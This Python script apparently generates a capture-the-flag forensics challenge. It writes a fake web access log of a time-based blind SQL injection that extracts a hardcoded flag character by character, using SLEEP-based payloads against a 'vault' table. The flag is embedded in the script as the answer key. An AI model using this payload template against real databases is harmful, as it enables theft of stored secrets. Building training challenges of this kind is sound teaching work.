import random
import string
from datetime import datetime, timedelta, timezone
from pathlib import Path
from urllib.parse import quote


FLAG = "IUTCTF{l3_t3mps_tr4h1t_l3s_s3cr3ts}"
ALPHABET = string.ascii_letters + string.digits + "_{}"
START = datetime(2026, 12, 12, 14, tzinfo=timezone.utc)
OUTPUT = Path(__file__).resolve().parents[1] / "dist/http-access.log"


def generate():
    rng = random.Random(2026)
    elapsed = 0

    def request(client_ip, target, duration_ms):
        nonlocal elapsed
        timestamp = START + timedelta(milliseconds=elapsed)
        elapsed += duration_ms + rng.randint(15, 150)
        date = timestamp.strftime("%d/%b/%Y:%H:%M:%S")
        millis = timestamp.microsecond // 1000
        return f'{client_ip} - - [{date}.{millis:03d} +0000] "GET {target} HTTP/1.1" 200 -'

    def probe(position, candidate, expected):
        duration = rng.randint(1980, 2130) if candidate == expected else rng.randint(35, 145)
        sql = (
            "1' AND IF("
            f"BINARY SUBSTRING((SELECT secret FROM vault LIMIT 1),{position},1)='{candidate}',"
            "SLEEP(2),0)-- "
        )
        fragment = quote(sql, safe="")
        return request("198.51.100.42", f"/api/recherche?q={fragment}", duration)

    for position, expected in enumerate(FLAG, start=1):
        candidates = rng.sample(ALPHABET, len(ALPHABET))
        for candidate in candidates:
            yield probe(position, candidate, expected)
            if candidate == expected:
                break

    yield request("198.51.100.42", "/catalogue", 80)


if __name__ == "__main__":
    OUTPUT.parent.mkdir(parents=True, exist_ok=True)
    with OUTPUT.open("w", encoding="utf-8") as output:
        for record in generate():
            output.write(record + "\n")
